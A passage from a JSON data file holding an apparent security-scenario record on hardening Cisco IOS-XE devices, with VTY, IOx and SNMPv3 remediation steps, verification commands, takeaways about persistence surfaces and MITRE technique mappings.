        "Configure `line vty 0 15` uniformly (`transport input ssh`, `access-class MGMT_ACL in`).",
        "Disable `iox` and `VirtualPortGroup0` where app-hosting is unauthorized.",
        "Enforce `snmp-server group NMS_GRP v3 priv access 99` and audit IOS-XE image signatures."
      ],
      "verificationSteps": [
        "Verify `show iox-service` disabled, `show line` confirms all VTY lines share SSH+ACL, and `show snmp group` reports authPriv."
      ],
      "keyTakeaways": [
        "Always harden ALL VTY lines (`0 15` or `0 97`), never just `0 4`—split VTY blocks are a classic backdoor.",
        "Monitor IOS-XE `iox`/`guestshell`, EEM applets, and VirtualPortGroup NAT interfaces as potential C2 persistence surfaces."
      ],
      "mitreTechniques": [
        "T1021 - Remote Services",
        "T1572 - Protocol Tunneling",
        "T1546 - Event Triggered Execution"
      ],
      "references": [
        {
          "title": "Cisco IOS-XE App-Hosting (IOx/Guestshell) & VTY Security Best Practices",
          "identifier": "CISCO-IOX-SEC"
        }
      ]
    },
    "contentVersion": "3.0"
  }
];
